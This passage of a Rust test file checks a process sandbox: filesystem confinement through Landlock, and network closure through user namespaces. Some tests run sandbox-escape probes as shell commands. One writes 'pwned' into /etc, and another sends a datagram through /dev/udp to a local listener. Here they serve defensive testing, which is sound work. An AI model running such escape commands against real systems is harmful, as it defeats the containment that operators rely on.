        let sandbox = Sandbox::new(work.path().to_path_buf()).with_linked(vec![shared.clone()]);
        let mut command = std::process::Command::new("sh");
        let outside = main.path().join("no.txt");
        command
            .arg("-c")
            .arg(format!(
                "echo a > target/a.txt; echo b > {}",
                outside.display()
            ))
            .current_dir(work.path());
        sandbox.apply(&mut command).unwrap();
        command.output().unwrap();
        assert!(shared.join("a.txt").is_file() && !outside.exists());
    }

    /// #148 (from #13 by mptfire): "all" closes UDP too, and the
    /// filesystem still works inside the namespace.
    #[test]
    fn all_closed_stops_a_datagram_and_keeps_the_filesystem() {
        use std::time::Duration;
        let listener = std::net::UdpSocket::bind("127.0.0.1:0").unwrap();
        let port = listener.local_addr().unwrap().port();
        listener
            .set_read_timeout(Some(Duration::from_millis(300)))
            .unwrap();
        std::net::UdpSocket::bind("127.0.0.1:0")
            .unwrap()
            .send_to(b"control", ("127.0.0.1", port))
            .unwrap();
        let mut buf = [0u8; 16];
        listener.recv_from(&mut buf).expect("control datagram");
        let output = match sandboxed_with(
            &format!("ls /usr/bin > out.txt && echo probe > /dev/udp/127.0.0.1/{port}; echo DONE"),
            Network::All,
        ) {
            Ok(output) => output,
            Err(error) => {
                eprintln!("skipped: user namespaces unavailable (fail-closed): {error}");
                return;
            }
        };
        assert!(
            String::from_utf8_lossy(&output.stdout).contains("DONE"),
            "{output:?}"
        );
        listener
            .set_read_timeout(Some(Duration::from_millis(700)))
            .unwrap();
        assert!(
            listener.recv_from(&mut buf).is_err(),
            "a datagram escaped the namespace"
        );
    }

    #[test]
    fn an_identity_map_line_is_decimal() {
        let mut buf = [0u8; 64];
        assert_eq!(identity_map_line(1000, &mut buf), b"1000 1000 1\n");
        assert_eq!(identity_map_line(0, &mut buf), b"0 0 1\n");
        assert_eq!(Network::parse("ALL"), Some(Network::All));
        assert_eq!(Network::parse("off"), Some(Network::Open));
        assert_eq!(Network::parse("udp"), None);
    }

    #[test]
    fn sandboxed_children_can_read_the_system_and_write_the_workspace() {
        let output = match sandboxed("ls /usr/bin > out.txt && echo ok") {
            Ok(output) => output,
            // Kernel or container without Landlock: not a failure of
            // the tool, recorded as skipped.
            Err(_) => {
                eprintln!("skipped: sandbox unavailable");
                return;
            }
        };
        assert!(output.status.success(), "{output:?}");
        assert!(std::fs::read_to_string("/dev/null").is_ok()); // sanity on host
    }

    #[test]
    fn sandboxed_children_cannot_write_outside_the_workspace() {
        let output = match sandboxed("echo pwned > /etc/gertie-sandbox-test") {
            Ok(output) => output,
            Err(_) => {
                eprintln!("skipped: sandbox unavailable");
                return;
            }
        };
        // The write itself is EACCES; sh reports failure. The file must
        // not exist.
        assert!(!std::path::Path::new("/etc/gertie-sandbox-test").exists());
        assert!(!output.status.success());
    }
}
